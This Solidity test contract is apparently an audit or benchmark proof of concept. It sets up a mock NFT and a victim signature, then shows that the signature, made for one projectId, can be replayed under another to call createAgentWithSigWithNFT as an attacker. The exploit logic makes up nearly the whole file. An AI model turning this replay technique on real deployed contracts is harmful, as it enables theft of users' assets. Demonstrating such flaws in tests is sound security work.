// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_394_L03_r1 is ExhibitHarness {
    MockERC721 nft;
    address victim;
    address attacker;
    uint256 constant PK = 0xA11CE;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        victim = vm.addr(PK);
        attacker = address(0xBEEF);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupNFT();

        bytes32 p1 = keccak256("project1");
        bytes32 p2 = keccak256("project2");
        string memory prop = "base64Proposal";
        string memory url = "https://example.com";

        bytes memory sig = _sign(p1, prop, url);

        vm.prank(attacker);
        blueprint.createAgentWithSigWithNFT(p1, prop, address(0), url, sig, 1);

        bool ok = _tryReplay(p2, prop, url, sig, 2);
        assertTrue(ok, "replay across projectId failed");
    }

    function _setupNFT() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
        nft.mint(victim, 2);
    }

    function _sign(bytes32 projectId, string memory prop, string memory url) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _tryReplay(
        bytes32 projectId,
        string memory prop,
        string memory url,
        bytes memory sig,
        uint256 tokenId
    ) private returns (bool) {
        vm.prank(attacker);
        (bool success,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
                projectId,
                prop,
                address(0),
                url,
                sig,
                tokenId
            )
        );
        return success;
    }
}
